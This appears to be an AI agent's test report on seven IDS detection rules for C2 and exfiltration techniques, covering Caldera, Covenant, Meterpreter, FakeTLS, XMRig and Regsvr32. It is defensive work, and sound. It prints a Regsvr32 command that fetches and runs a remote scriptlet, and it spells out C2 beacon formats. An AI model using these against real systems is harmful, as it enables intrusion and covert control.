# MMT-Security rules — issue #91 batch 3, group G3 (C2, encrypted channels and cloud services)

Engine: **MMT-Security 1.2.20 (a78a4fd)** using **MMT-DPI 1.10.3 (6a0afb46)**, Docker image `attack-us26-b2/mmt:1.2.20` (arm64), via the `mmt-test-rule` / `dpi-lookup` shim (`~/experiments/attack-us26-b3/bin/env.sh` → b2 shims). `probe_attrs.sh` gave a non-zero extraction count on this DPI build for every attribute the rules read: http.method, http.uri, http.user_agent, http.cookie, tcp.p_payload, tcp.payload_len, tcp.src_port, tcp.dest_port, ip.src, ip.dst.
Skill: `mmt-rule-generator` v1.17.0, run **unattended**, once per technique; I made the design choices myself and recorded them below.
Where: **every compile, engine run and capture ran on the DGX (`dgx-spark-remote`, Ubuntu 24.04 arm64)**, in `~/experiments/attack-us26-b3/rulegen/mmt-G3/`. Rule XML and this report were written on the Mac and copied to the DGX for testing. Nothing MMT-related ran on the Mac.
Git: I ran no git commands; the orchestrator commits.

**Overall status: PARTIAL.** I wrote 7 rules for 7 of the 10 captures (ids 415–421). Each passes its full gate: compiles with -Werror, fires on its attack trace as both pcap and pcapng, and gives 0 alerts on the same-protocol benign trace, all 8 cyberlab benign-noise traces, the other G3 traces (benign and other techniques), and 63 traces from other groups and batch 2 used as negatives (benign and other-technique attack traces; 62 for rule 415, which takes the other lab's caldera-beacon as an attack trace). I wrote no rule for 3 captures (reasons below). Why PARTIAL:
- Rule 418 rests on a DPI WORKAROUND: it hand-parses TLS from the payload because the DPI exposes no certificate fields.
- `--valgrind` cannot run through the shim (it would wrap the docker client).
- All attack evidence is reimplementation or crafted traffic. None comes from the real tool binaries.

## Fairness statement

**Given:** the 10 technique ids and the G3 capture metadata lines (group, capture, tactic, technique, sub, origin, attack, protocol, tool). Nothing else about the dataset.

**Looked at (all fetched in this run):**
- ATT&CK pages via `fetch_intel.py` for T1041, T1104, T1665, T1573.002, T1001.003, T1496, T1218.010, T1537, T1567.002 and T1585.001, plus `--capec` against the MITRE CAPEC STIX bundle (no pattern is mapped to any of the 10).
- Tool sources at pinned commits:
  - Caldera: Sandcat `gocat/contact/api.go` and `gocat/sandcat.go`, and the Caldera server's `app/api/rest_api.py`.
  - Covenant: `DefaultHttpProfile.yaml`.
  - Metasploit: `uri_checksum.rb`, `reverse_http.rb`, `reverse_https.rb`, `payload/uuid.rb` and the `Meterpreter-HTTP-Communication.md` wiki page, plus rex-socket `ssl.rb`.
  - FakeTLS: `server.go` and the repo page.
  - XMRig: `Client.cpp`.
  - Regsvr32: the LOLBAS Regsvr32 page and the atomic-red-team T1218.010 page.
- Standards and detection write-ups: RFC 8446, the Snort rule doc 1:45549, the Corelight Caldera write-up and the IPSJ "TLS Lie Detector" paper.
- Two pages did not load: the RSA NetWitness Covenant blog (HTTP 401) and the Didier Stevens Meterpreter post (HTTP 429). Neither is cited as read.
- The lab README `lab/shared/G3/README.md` and the G3 traces.

**Not touched:**
- Nothing under `~/datasets/`, and no US26 or CSE-CIC-IDS2018 pcap, CSV, label or paper result table.
- No other writer's work dir or rule file. I listed the shared `mmt-rules/` dir once to avoid id clashes (395–402 exist; not read).
- I tuned rules only on the G3 lab traces and my crafted trace. Other groups' traces (`traces/attack-us26-b3-g4-*`, `http-delivery`, `smtp-delivery`, `samba-ad`, `caldera-http`) and the batch-2 `samba-ad` / `forced-auth` / `loic` traces served only as negatives.
- One exception: the other lab's `caldera-http/caldera-beacon.pcap` showed a different User-Agent from the G3 lab. I did not take it from that trace. I checked the Sandcat source (`gocat/sandcat.go`), which confirms its default UA is a Chrome/60 string, and widened rule 415 on the strength of that source.

## Lab method and provenance labels

- **reimplementation**: the G3 lab traces built by the lab builders on the DGX (cyberlab, isolated, pinned images). Each emits the wire bytes the tool's public source documents, with payloads made inert (README in `lab/shared/G3/`). Every G3 attack trace is in this class.
- **real**: the G3 benign traces (HTTP browsing, TLS 1.2, generic JSON-RPC) and the 8 cyberlab benign-noise traces (`~/experiments/attack-us26-b2/refresh/traces/benign-noise/`: browser-cdn-burst, dns, internet-scan, rdp, smb, tls-retry-reset, tls-retry-reset-nat, win-keepalive).
- **crafted** (Python stdlib packet writers, on the DGX; inert bodies, placeholder values):
  - `lab/mmt/G3/msf_long_uri.pcap` (2.7 KB, `gen_msf_long_uri.py`): three HTTP exchanges with Meterpreter "long" URIs, one INITW (checksum8 92, 40 chars, GET) and two CONN (98, 50 chars, POST). I made it because the lab trace has only the 4-character short URI, while modern Metasploit uses long URIs.
  - `lab/mmt/G3/msf_uri_edge.pcap` (`gen_g3_extra.py`): a 5-character short INITW URI (the length the source produces) and a 27-character CONN URI (the UUID minimum, 5 + 22).
  - `lab/mmt/G3/xmrig_compact.pcap` (`gen_g3_extra.py`): XMRig login and submit as compact JSON (no spaces), the form XMRig's rapidjson Writer emits. The lab trace uses spaced JSON.
- **real (extra, mine)**: `lab/mmt/G3/tls_nosni_san.pcap` and `tls_nosni_nosan.pcap` (`gen_tls_nosni.sh`).
  - Built from two real TLS 1.2 sessions each, made with stdlib `ssl` and the `openssl` CLI inside the pinned `python:3.12-slim` image (`--network none`, loopback), captured by a `cyberlab/tools:local` tcpdump sidecar in the same netns.
  - In both, the client connects by IP without SNI.
  - The server certificate has a subjectAltName in the first (the negative for rule 418) and none in the second (a positive control).
  - The throwaway lab keys were not kept in the repo.
- All extra traces are under 13 KB. Their SHA256 sums (and the generators') are in `lab/mmt/G3/SHA256SUMS`.
- Containers: my tshark and capture containers were labelled `attack-us26-b3-mmt-g3`; the MMT shim's containers carry the shim's own label (`attack-us26-b2=mmt`). At most 2 of mine ran at a time.
- HOME_NET/EXTERNAL_NET are not used by any G3 rule, so the benign-noise runs needed no HOME_NET override.
- Test logs: `lab/mmt/G3/logs/logs-<id>.txt` holds the main gate: the G3 attack trace against the G3 benign traces, the other G3 attack traces and the 8 benign-noise traces. `logs-415b.txt` and `logs-417b.txt` hold the extra attack traces. `xlogs-<id>.txt` holds the pcapng attack copy against 63 cross-group traces (62 for 415).

## Per-technique results

| Capture (metadata) | Rule | Provenance | Attack alerts | Alerts on negatives (same-proto benign + 8 benign-noise + other G3 + 63 cross-group) | Gate |
|---|---|---|---|---|---|
| T1041 Exfiltration over C2 HTTP (Caldera) | 415 caldera_sandcat_http_c2 | reimplementation | caldera: 4 (pcapng 4); other lab's caldera-beacon: 5 | 0 | PASS |
| T1104 Multi-Stage Channels (RDP, Covenant) | 416 covenant_default_http_profile | reimplementation (HTTP stage only) | covenant: 3 (pcapng 3) | 0 | PASS (covers the Covenant HTTP element only) |
| T1665 Hide Infrastructure HTTP (Metasploit, HTTP server) | 417 meterpreter_http_uri_checksum | reimplementation + crafted | msf-http: 3 (pcapng 3); msf_long_uri: 3; msf_uri_edge: 2 | 0 | PASS |
| T1573.002 Encrypted Channel SSL (Metasploit, OpenSSL) | 418 tls_no_sni_cert_without_san | reimplementation over real TLS 1.2 | msf-tls: 3 (pcapng 3); tls_nosni_nosan control: 2 | 0 (incl. the two TLS benign traces with the same certificate and SNI, and tls_nosni_san: no SNI, certificate with SAN) | PASS, PARTIAL (DPI WORKAROUND, heuristic) |
| T1001.003 Data Obfuscation TLS (FakeTLS) | 419 faketls_short_appdata_record | reimplementation | faketls: 2 (pcapng 2) | 0 | PASS |
| T1496 Resource Hijacking (XMRig) | 420 xmrig_stratum_login_submit | reimplementation | stratum: 3 (pcapng 3); xmrig_compact: 2 | 0 (incl. generic JSON-RPC on the same port) | PASS |
| T1218.010 Regsvr32 TLS | 421 regsvr32_sct_scriptlet_fetch | reimplementation (cleartext HTTP variant) | regsvr32: 2 (pcapng 2) | 0 | PASS on HTTP; expected to miss the TLS capture |
| T1537 Transfer Data to Cloud Account TCP (OneDrive) | **no rule** | — | — | — | see below |
| T1567.002 Exfiltration over Web Service TCP (Google Drive) | **no rule** | — | — | — | see below |
| T1585.001 Establish Accounts TCP (social sites) | **no rule** | — | — | — | see below |

**Total: 7 rules (415–421), all RESULT PASS. 3 captures without a rule.** Unused ids: 422–432.

**FPR on lab negatives:** 0 alerts per rule on every negative trace above. The benign set covers HTTP, TLS (incl. the same self-signed certificate), JSON-RPC, DNS, RDP, SMB, scanning, keepalive, FTP, SNMP, SMTP, LDAP/Kerberos/SMB AD and LOIC. This is lab FPR only. Dataset FPR is unknown to me by design.

**Cross-detection among G3 traces:** each rule fires only on its own technique's trace. Rule 415 also fires on the other lab's Caldera beacon, which is the right answer for that trace.

## Assumptions stated for the protocol column

- **T1218.010 (labelled TLS):** I target the cleartext HTTP `.sct` fetch the lab reproduces. Over TLS, only the SNI and certificate are visible, and nothing there separates a scriptlet download from any other HTTPS download. Rule 421 is therefore expected to miss a TLS-only capture.
- **T1104 (protocol "-", RDP + Covenant):** the rule covers only the Covenant HTTP C2 stage. The RDP session is encrypted and was not reproduced, and the multi-stage correlation (stage 1 to stage 2 on unrelated hosts) is not modelled.
- **T1665 (HTTP):** the rule detects the Metasploit HTTP C2 that the hidden infrastructure serves. It does not detect the proxy hop itself. The lab's `Via` / `X-Forwarded-For` headers are ordinary proxy headers, not a signal.
- **T1041 (HTTP, Caldera):** I take the HTTP contact (Sandcat /beacon) and Caldera's file endpoints as the C2 channel that the exfiltration uses.

## How the attack works and how the rule detects it

### Rule 415 — Caldera Sandcat HTTP C2 (T1041)

**Attack.** A Caldera agent (Sandcat) runs on the victim and beacons to the Caldera server by POSTing base64-encoded JSON (host profile, then command results) to the fixed endpoint /beacon. It fetches payloads with POST /file/download (header `file: <name>`), and the Caldera server accepts file uploads at POST /file/upload, the endpoint its exfiltration uses. The stolen data travels inside the same HTTP C2 channel, which is T1041.

**Signal.** HTTP, client to server: method POST, http.uri exactly /beacon, /file/upload or /file/download, and a User-Agent that is one of three: Sandcat's built-in default (`Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/60.0.3112.113 Safari/537.36`), Go's `Go-http-client/` (Sandcat with an empty user agent), or `curl/` (the curl command line Caldera gives for downloading an agent, per the Corelight write-up; curl for uploads is ASSUMED, no fetched page shows it). The paths are hard-coded in the agent and server. Browsers do not POST to them with a 2017-era Chrome 60 UA, a Go client or curl.

**Rule logic.** A delay-0 THEN property. Event 1 calls `em_caldera_c2(http.method, http.uri, http.user_agent)`: exact compares on the method and URI, then a prefix or exact compare on the UA. Event 2 adds the IP pair. One alert per matching request.

**Look-alikes.** Web analytics "beacon" endpoints receive navigator.sendBeacon POSTs, but from current browser UAs. The rule excludes them unless the UA is exactly Sandcat's Chrome/60 string. A Go or curl client POSTing to an unrelated app's /file/upload would match. That is the main FP risk, and none of the benign traces had one.

**Evasions.** Setting a custom userAgent, using HTTPS (URI hidden), or switching Sandcat to another contact (TCP, UDP, DNS, websocket, gist) evades the rule. A changed server path would also evade it, but that needs a modified server.

**Sources.**
- Attack: https://raw.githubusercontent.com/mitre/sandcat/1a688193ede137bb62d99084823fefd06d7f3e7d/gocat/contact/api.go — API_BEACON "/beacon", POST /file/download with file/platform/paw headers
- Attack: https://raw.githubusercontent.com/mitre/sandcat/1a688193ede137bb62d99084823fefd06d7f3e7d/gocat/sandcat.go — default userAgent Chrome/60.0.3112.113
- Attack: https://raw.githubusercontent.com/mitre/caldera/master/app/api/rest_api.py — server routes /file/download and POST /file/upload
- Detection: https://corelight.com/blog/understanding-and-detecting-mitre-caldera-with-zeek — Zeek signatures for Caldera agent C2 and file downloads

**References.**
- ATT&CK: T1041 https://attack.mitre.org/techniques/T1041/ — Exfiltration Over C2 Channel
- CAPEC: none found — searched: fetch_intel.py T1041 --capec (MITRE CAPEC STIX bundle, no pattern mapped)
- CVE: none found — searched: the ATT&CK page and the tool sources cited above (the technique abuses no vulnerability)

### Rule 416 — Covenant default HTTP profile (T1104)

**Attack.** In a multi-stage C2, a first stage drops a fuller RAT that talks to a second-stage server. Here the Covenant Grunt is the HTTP stage. With its DefaultHttpProfile it polls GET /en-us/index.html|docs.html|test.html and posts tasking output as `i=a19ea23062db990386a3a478cb89d52e&data=<base64>&session=75db-99b1-25fe4e9afbe58696-320bea73`. Every request carries a fixed Chrome 41 UA and the Cookie `ASPSESSIONID={GUID}; SESSIONID=1552332971750`.

**Signal.** HTTP, client to server: http.cookie contains `SESSIONID=1552332971750`. The value is a literal constant in the default profile, sent on every request, never issued by a server. A real application's session cookie is random per session, so this exact value does not occur in benign traffic.

**Rule logic.** A delay-0 THEN property. Event 1 is `#strstr(http.cookie, 'SESSIONID=1552332971750') != 0` and event 2 adds the IP pair. One alert per Grunt request.

**Look-alikes.** An ASP site's ASPSESSIONID cookie contains "SESSIONID=", but never this value. No benign trace carried it.

**Evasions.** A custom Covenant profile (any other cookie), an HTTPS listener, or the RDP part of the capture. The rule covers neither the RDP session nor the stage-to-stage link.

**Sources.**
- Attack: https://raw.githubusercontent.com/cobbr/Covenant/15b1fad37f29affb75c4652566d0123c20d5afd9/Covenant/Data/Profiles/DefaultHttpProfile.yaml — default URLs, UA, Cookie and POST body
- Attack: https://attack.mitre.org/techniques/T1104/ — Multi-Stage Channels
- Detection: none found — searched: web search for Covenant default-profile detection, RSA NetWitness Covenant blog (HTTP 401, not read)

**References.**
- ATT&CK: T1104 https://attack.mitre.org/techniques/T1104/ — Multi-Stage Channels
- CAPEC: none found — searched: fetch_intel.py T1104 --capec (MITRE CAPEC STIX bundle, no pattern mapped)
- CVE: none found — searched: the ATT&CK page and the tool sources cited above (the technique abuses no vulnerability)

### Rule 417 — Meterpreter HTTP URI checksum (T1665)

**Attack.** The operator hides the Metasploit handler behind a proxy or redirector, so the victim's Meterpreter talks to an innocuous-looking front host. The C2 still uses Metasploit's URI scheme. The stager's first request is a random base64url URI whose 8-bit byte sum equals an INIT_* constant (92 for the Windows/native stager). The handler replies with a connection id URI, a CONN URI with checksum 98, which the session then polls. Short initial URLs are 5 bytes; long ones are 30–128 bytes.

**Signal.** HTTP, client to server: the path (query and one trailing slash dropped) is a single segment made only of base64url characters. Either:
- **short form:** 4–5 characters, method GET, checksum8 == 92; or
- **long form:** 27–128 characters (UUID minimum 5 + 22), not plain lower-case hex, checksum8 in {80, 84, 88, 92, 95, 98}.

It is distinctive because the handler routes only these checksums and lengths, while ordinary single-segment paths are words, files with extensions, or hex ids.

**Rule logic.** A delay-0 THEN property. Event 1 calls `em_msf_uri(http.method, http.uri)`, which strips the query and trailing slash, checks the charset and length, sums the bytes mod 256 and compares against the set. Event 2 adds the IP pair.

**Look-alikes.** A random benign short path has about a 1/256 chance of matching the short form. Long base64url tokens in paths have about 6/256. Hex UUID/hash paths are excluded by the non-hex test, and multi-segment REST paths by the single-segment test. No benign trace matched.

**Evasions.** HTTPS (URI encrypted), a LURI prefix or a C2 profile URI (multi-segment), or Metasploit HTTP C2 profiles that move the id into a cookie or parameter. The proxy hop (`Via`, `X-Forwarded-For`) is not used as a signal.

**Sources.**
- Attack: https://raw.githubusercontent.com/rapid7/metasploit-framework/e5ae2aa5121bcc419b131c3ed38cdbe8a6de7764/lib/rex/payloads/meterpreter/uri_checksum.rb — URI_CHECKSUM_INITW 92, INITP 80, INITJ 88, INITPH 84, INIT_CONN 95, CONN 98; base64url
- Attack: https://raw.githubusercontent.com/rapid7/metasploit-framework/master/docs/metasploit-framework.wiki/Meterpreter-HTTP-Communication.md — short URL 5 bytes, long URL 30 to 128 bytes
- Attack: https://raw.githubusercontent.com/rapid7/metasploit-framework/master/lib/msf/core/payload/uuid.rb — UriLength 22 (so URI_CHECKSUM_UUID_MIN_LEN = 27)
- Attack: https://attack.mitre.org/techniques/T1665/ — Hide Infrastructure
- Detection: none found — searched: web search for Meterpreter URI checksum detection, Didier Stevens post on detecting Meterpreter reverse HTTP (HTTP 429, not read)

**References.**
- ATT&CK: T1665 https://attack.mitre.org/techniques/T1665/ — Hide Infrastructure
- CAPEC: none found — searched: fetch_intel.py T1665 --capec (MITRE CAPEC STIX bundle, no pattern mapped)
- CVE: none found — searched: the ATT&CK page and the tool sources cited above (the technique abuses no vulnerability)

### Rule 418 — TLS without SNI answered by a certificate without subjectAltName (T1573.002)

**Attack.** Meterpreter reverse_https wraps its HTTP C2 in TLS, so the commands are protected by the TLS asymmetric key exchange. The stager is ASSUMED to connect to the handler by IP address (LHOST given as an address, as the lab reproduces), so its ClientHello carries no server_name. No fetched page states this. Unless the operator supplies a certificate, the handler presents one that rex-socket generates on the fly: random subject and issuer names, and only a basicConstraints CA:FALSE extension.

**Signal.** TLS over TCP, two packets on one connection:
1. **Client to server:** a whole ClientHello with no server_name extension.
2. **Server to client, within 5 s, on the reversed 4-tuple:** a cleartext Certificate handshake (TLS ≤ 1.2) whose leaf certificate is wholly in the segment and contains no subjectAltName extension (DER OID bytes 06 03 55 1D 11).

It is distinctive because browsers and API clients send SNI to named services, and publicly trusted server certificates must carry subjectAltName (CA/Browser Forum Baseline Requirements). A nameless session to a server with a bare generated certificate is what a C2 handler (or an unmanaged appliance) looks like.

**Rule logic.** A THEN property with delay 0–5 s. Event 1 is `em_ch_nosni(tcp.p_payload)`, which walks the ClientHello and returns 1 when no extension of type 0 is present. Event 2 back-references the reversed addresses and ports and calls `em_cert_nosan(tcp.p_payload)`, which walks records and handshake messages to the type-11 Certificate and scans the leaf DER for the SAN OID. It is a DPI WORKAROUND: MMT-DPI 1.10.3 exposes no certificate or extension attributes, and "SNI absent" cannot be expressed because a missing attribute filters the event out. (On this build `ssl.server_name` carried the certificate CN `WIN-7PACILN5L1G` on the no-SNI sessions, so the absence of SNI cannot be read from it either.)

**Look-alikes.** The two benign TLS traces use the very same self-signed certificate but send SNI, and stay silent. That shows the SNI clause is what discriminates in the lab. Expected FPs in production: HTTPS management interfaces (printers, iLO/iDRAC, NAS, hypervisors) reached by IP that serve a self-made certificate without SAN. Across all G3, cross-group and benign-noise traces, the only ClientHellos without SNI are in msf-tls.pcap (counted with tshark), so I built a real negative: `tls_nosni_san.pcap` (no SNI, certificate with SAN) gives 0 alerts, and its control `tls_nosni_nosan.pcap` gives 2. The rule has no port constraint, so RDP over TLS (self-signed host certificate without SAN) is a likely look-alike if the client omits SNI. The benign-noise `rdp.pcap` contains no TLS handshake, so it does not cover this case.

**Evasions.** TLS 1.3 encrypts the Certificate. HandlerSSLCert with a CA-issued certificate has a SAN. A stager that connects by hostname sends SNI. A leaf certificate split across TCP segments is not parsed. JA3/JA4 fingerprints were not used because the lab client is Python, not Meterpreter.

**Sources.**
- Attack: https://raw.githubusercontent.com/rapid7/rex-socket/master/lib/rex/socket/ssl.rb — ssl_generate_certificate: random subject and issuer, only basicConstraints CA:FALSE
- Attack: https://raw.githubusercontent.com/rapid7/metasploit-framework/master/lib/msf/core/handler/reverse_https.rb — reverse_https handler (HTTP over SSL)
- Attack: https://raw.githubusercontent.com/cabforum/servercert/main/docs/BR.md — Baseline Requirements: subscriber certificates carry FQDNs or IPs in subjectAltName
- Detection: none found — searched: web search for Meterpreter reverse_https certificate and TLS detection

**References.**
- ATT&CK: T1573.002 https://attack.mitre.org/techniques/T1573/002/ — Encrypted Channel: Asymmetric Cryptography
- CAPEC: none found — searched: fetch_intel.py T1573.002 --capec (MITRE CAPEC STIX bundle, no pattern mapped)
- CVE: none found — searched: the ATT&CK page and the tool sources cited above (the technique abuses no vulnerability)

### Rule 419 — FakeTLS short application_data record (T1001.003)

**Attack.** FakeTLS makes C2 look like HTTPS. The client sends a ClientHello-shaped record and the server answers with a canned ServerHello, ChangeCipherSpec and four application_data records of random bytes, with no real key exchange. Commands and output are then RC4-encrypted and framed as TLS 1.3 application_data records (`17 03 03` + 2-byte length) whose length equals the plaintext length.

**Signal.** TCP, either direction: a segment that is exactly one or more whole TLS records (types 20–23, version 03 01..03 04), at least one of them application_data (type 23) with a length of 1–15 bytes. Every real TLS cipher suite adds at least a 16-byte AEAD tag (TLS 1.3 also adds the inner content-type byte) or a MAC to each record. A 3- or 9-byte application_data record is impossible in real TLS but natural for an RC4-framed short command.

**Rule logic.** A delay-0 THEN property. Event 1 calls `em_short_appdata(tcp.p_payload, tcp.payload_len)`, which walks the record headers. It requires every header to be valid and the record lengths to sum exactly to the segment, and flags a type-23 record shorter than 16 bytes. Event 2 adds the IP pair. In the lab it fired on the two short commands (3- and 9-byte records).

**Look-alikes.** Real TLS 1.2 and 1.3 records never go under 16 bytes. The benign TLS traces and the benign-noise TLS scenarios (tls-retry-reset, browser-cdn-burst) gave 0 alerts. A non-TLS protocol on 443 whose segment happens to start with 17 03 03 and has a length matching the segment is the only accidental match, and it is very unlikely.

**Evasions.** Commands or output of 16 bytes or more, padding, or coalescing several commands into one long record. A FakeTLS session carrying only long records is missed. The all-zero ServerHello random described in the lab README was deliberately not used: the FakeTLS source fills it with `rand.Read`, so it is not a property of the real tool.

**Sources.**
- Attack: https://raw.githubusercontent.com/raykaryshyn/FakeTLS/a8895ce19251b648d2e215c9b960f34e03f7be2a/server.go — record header 17 03 03 + uint16 len(cmd), RC4 body; canned handshake record sizes
- Attack: https://www.rfc-editor.org/rfc/rfc8446.txt — TLS 1.3 record protection adds an AEAD tag and inner content type
- Detection: https://www.jstage.jst.go.jp/article/ipsjjip/32/0/32_1114/_pdf — "Can We Create a TLS Lie Detector?", detecting traffic that only pretends to be TLS with randomness tests on the record data (the text uses "randomness" throughout); this rule uses a structural test instead

**References.**
- ATT&CK: T1001.003 https://attack.mitre.org/techniques/T1001/003/ — Data Obfuscation: Protocol or Service Impersonation
- CAPEC: none found — searched: fetch_intel.py T1001.003 --capec (MITRE CAPEC STIX bundle, no pattern mapped)
- CVE: none found — searched: the ATT&CK page and the tool sources cited above (the technique abuses no vulnerability)

### Rule 420 — XMRig Stratum login and submit (T1496)

**Attack.** After the miner (XMRig) is downloaded and run, it logs in to a mining pool over Stratum, line-delimited JSON-RPC over TCP. It sends `{"method":"login","params":{"login":<wallet>,"pass":..,"agent":"XMRig/.."}}`, receives jobs, and sends `{"method":"submit","params":{"id":..,"job_id":..,"nonce":..,"result":..}}` for each share, spending the victim's CPU.

**Signal.** TCP payload, client to pool, any port: the first `"method"` key's value is `"login"` with the keys `"agent"` and `"pass"` present, or `"submit"` with `"job_id"` and `"nonce"` present. Whitespace after the colon is tolerated: real XMRig writes compact JSON, while the lab writes `": "`. These method and key names are the Monero Stratum mining dialect. Generic JSON-RPC (`ping`, `status`, `get_info`, `version`) does not combine them.

**Rule logic.** A delay-0 THEN property. Event 1 calls `em_stratum(tcp.p_payload, tcp.payload_len)`, a bounded scan (4 KB cap). Event 2 adds the IP pair. One alert per login or submit segment (3 in the lab: 1 login and 2 submits; 2 on the crafted compact-JSON trace).

**Look-alikes.** Same-port generic JSON-RPC (lab benign) gave 0 alerts. A web API that posts JSON with a "method":"login" field and "agent"/"pass" keys could match. Such a request would be HTTP-wrapped, and the scan only reads the first "method", so the JSON would have to sit near the start of the segment. None was seen.

**Evasions.** Stratum over TLS (`stratum+ssl`), proxies that re-encode, and other miner dialects (`mining.subscribe`/`mining.submit`, Stratum V2) are not covered. Neither is the download of the miner over HTTPS (the capture's "download" step).

**Sources.**
- Attack: https://raw.githubusercontent.com/xmrig/xmrig/05dd6dcc406799ba21914c2384f51cb2d59b45ce/src/base/net/stratum/Client.cpp — login params login/pass/agent/rigid, submit params id/job_id/nonce/result
- Detection: https://www.snort.org/rule_docs/1-45549 — Talos rule: TCP stratum data with "method", "agent" and "XMRig" (XMRig pool login)

**References.**
- ATT&CK: T1496 https://attack.mitre.org/techniques/T1496/ — Resource Hijacking
- CAPEC: none found — searched: fetch_intel.py T1496 --capec (MITRE CAPEC STIX bundle, no pattern mapped)
- CVE: none found — searched: the ATT&CK page and the tool sources cited above (the technique abuses no vulnerability)

### Rule 421 — Regsvr32 scriptlet (.sct) fetch (T1218.010)

**Attack.** In "Squiblydoo", `regsvr32.exe /s /n /u /i:http://host/file.sct scrobj.dll` makes the signed Windows binary download a COM scriptlet (XML with `<scriptlet><registration>` and a script block) and run its script, without registering anything. The application allow-list sees only regsvr32.

**Signal.** HTTP, client to server: GET whose http.uri path (before `?` or `#`) ends in `.sct`, case-insensitive. Windows Script Component files are effectively never fetched from the web outside this technique.

**Rule logic.** A delay-0 THEN property. Event 1 calls `em_sct_uri(http.method, http.uri)` and event 2 adds the IP pair. The lab's "Microsoft BITS/7.8" User-Agent is deliberately not used, because no source ties it to regsvr32.

**Look-alikes.** Developers fetching .sct files from a code server, which is rare. No benign trace matched.

**Evasions.** HTTPS (the dataset capture is labelled TLS, so this rule is expected to miss it), a scriptlet served under another extension or a URL without an extension, and a scriptlet loaded from a UNC path over SMB.

**Sources.**
- Attack: https://attack.mitre.org/techniques/T1218/010/ — Regsvr32 proxy execution, "Squiblydoo"
- Attack: https://raw.githubusercontent.com/redcanaryco/atomic-red-team/master/atomics/T1218.010/T1218.010.md — regsvr32 /s /u /i:<.sct> scrobj.dll tests
- Detection: https://lolbas-project.github.io/lolbas/Binaries/Regsvr32/ — lists Sigma detections for regsvr32 remote SCT and regsvr32 network activity

**References.**
- ATT&CK: T1218.010 https://attack.mitre.org/techniques/T1218/010/ — System Binary Proxy Execution: Regsvr32
- CAPEC: none found — searched: fetch_intel.py T1218.010 --capec (MITRE CAPEC STIX bundle, no pattern mapped)
- CVE: none found — searched: the ATT&CK page and the tool sources cited above (the technique abuses no vulnerability)

## No-rule captures (with reasons)

- **T1537 Transfer Data to Cloud Account (OneDrive, TCP).** The only cleartext discriminator is the TLS SNI `onedrive.live.com`. Benign OneDrive sync from every Windows host carries the same SNI, and the transfer to another account of the same provider happens inside the encrypted session (ATT&CK notes it blends into normal traffic to the same provider). An SNI rule would be presence-only ("OneDrive in use") with a near-certain FP flood. The lab's self-signed certificate is shared by all lab modes and benign, so it is not a discriminator either.
- **T1567.002 Exfiltration to Cloud Storage (Google Drive, TCP).** Same reasoning, worse: the SNI `www.googleapis.com` is used by essentially every Chrome, Android and Google-API client. Volume or ratio heuristics would need upload-size baselines that the small lab flows cannot support. No rule.
- **T1585.001 Establish Social Media Accounts (TCP).** On the wire this is an ordinary web sign-up to github.com, facebook.com or signup.live.com. Those sites are HTTPS-only, so in real traffic only the SNI is visible, and that is identical to any user browsing them. The lab's cleartext POST /signup with a brand Host header is a lab artefact. A rule would be presence-only for normal user behaviour, and ATT&CK itself places this technique largely outside defender visibility. No rule.

## DPI gap / workaround (rule 418)

MMT-DPI 1.10.3's `ssl` protocol offers `server_name, tls_content_type, tls_version, tls_length, tls_alpn, tls_sni_hidden, tls_ja4`. It has no certificate fields (subject, issuer, extensions, SAN) and no handshake-type attribute. Absence of an attribute cannot be tested, since a missing attribute removes the event. Rule 418 therefore hand-parses `tcp.p_payload` (WORKAROUND, so PARTIAL). DPI request (note only, unattended, no issue filed): add `ssl.handshake_type`, `ssl.sni_present`, `ssl.cert_subject`, `ssl.cert_issuer`, `ssl.cert_has_san` / `ssl.cert_san` and `ssl.cert_self_signed`. Also, `ssl.server_name` currently carries the certificate CN when the ClientHello has no SNI, which makes "SNI absent" undetectable from that attribute.

## Exact test commands (on the DGX)

```bash
ssh dgx-spark-remote
. ~/experiments/attack-us26-b3/bin/env.sh
cd ~/experiments/attack-us26-b3/rulegen/mmt-G3       # rules-tested/ = copies of mmt-rules/41[5-9]*,42[01]*
T=~/experiments/attack-us26-b3/traces; BN=~/experiments/attack-us26-b2/refresh/traces/benign-noise
# main gate per rule: own attack trace; every other G3 trace and all 8 benign-noise traces as --benign
mmt-test-rule --rule rules-tested/415.caldera_sandcat_http_c2.xml --id 415 --attack $T/g3-http-c2/caldera.pcap \
  --benign $T/g3-http-c2/benign.pcap --benign $T/g3-http-c2/covenant.pcap ... --benign $BN/win-keepalive.pcap
# (416 covenant.pcap, 417 msf-http.pcap, 418 g3-tls-c2/msf-tls.pcap, 419 g3-faketls/attack.pcap,
#  420 g3-xmrig-stratum/attack.pcap, 421 regsvr32.pcap)
# extra attack traces
mmt-test-rule --rule rules-tested/415.caldera_sandcat_http_c2.xml --id 415 --attack $T/caldera-http/caldera-beacon.pcap --benign $T/caldera-http/http-browse.pcap
python3 -I rules-tested/gen_msf_long_uri.py pcap/msf_long_uri.pcap      # crafted
python3 -I rules-tested/gen_g3_extra.py pcap                             # crafted: msf_uri_edge.pcap, xmrig_compact.pcap
# real TLS no-SNI pair: python:3.12-slim runs gen_tls_nosni.sh (--network none), cyberlab/tools tcpdump -i lo sidecar, split at frame 30
mmt-test-rule --rule rules-tested/418.tls_no_sni_cert_without_san.xml --id 418 --attack pcap/tls_nosni_nosan.pcap --benign pcap/tls_nosni_san.pcap
mmt-test-rule --rule rules-tested/417.meterpreter_http_uri_checksum.xml --id 417 --attack pcap/msf_long_uri.pcap --benign $T/g3-http-c2/benign.pcap
# pcapng + cross-group negatives: --attack $T/<lab>/profiles/pcapng/<mode>.pcapng, --benign every non-G3 b3 trace + b2 samba-ad/forced-auth/loic
```

## Deviations

- **Skill git steps skipped:** the repo sync, `git rev-parse` pinning, `next_rule_id.sh` (ids come from the brief's range 415–432), `check/` registration and Step 8/9 PR. The task forbids all git. Rules were tested through the shim from a work dir, not from an mmt-security checkout.
- **No separate `$WORK` files:** no `brief.md`, `research.md`, `attack-signal.md` or `questions.md` were written. The research, design choices and seven-part explanations live in this report and the rule headers. `check_attack_signal.py` ran in `--report` mode over this report and all 7 rules (RESULT PASS), not in `--explanation` mode.
- **Per-rule cyberlab missions not run.** The batch lab builders' G3 traces are the evidence, plus my crafted traces and one small real-TLS capture (2 containers at most, labelled `attack-us26-b3-mmt-g3`).
- **`--valgrind` not run:** the shim cannot wrap valgrind around the dockerised engine.
- **Lab markers not used where they contradict the tool source:**
  - FakeTLS all-zero ServerHello random (source uses `rand.Read`).
  - MSF short URI of 4 characters (the source and wiki say 5 bytes; I accept 4–5 so the lab trace still counts).
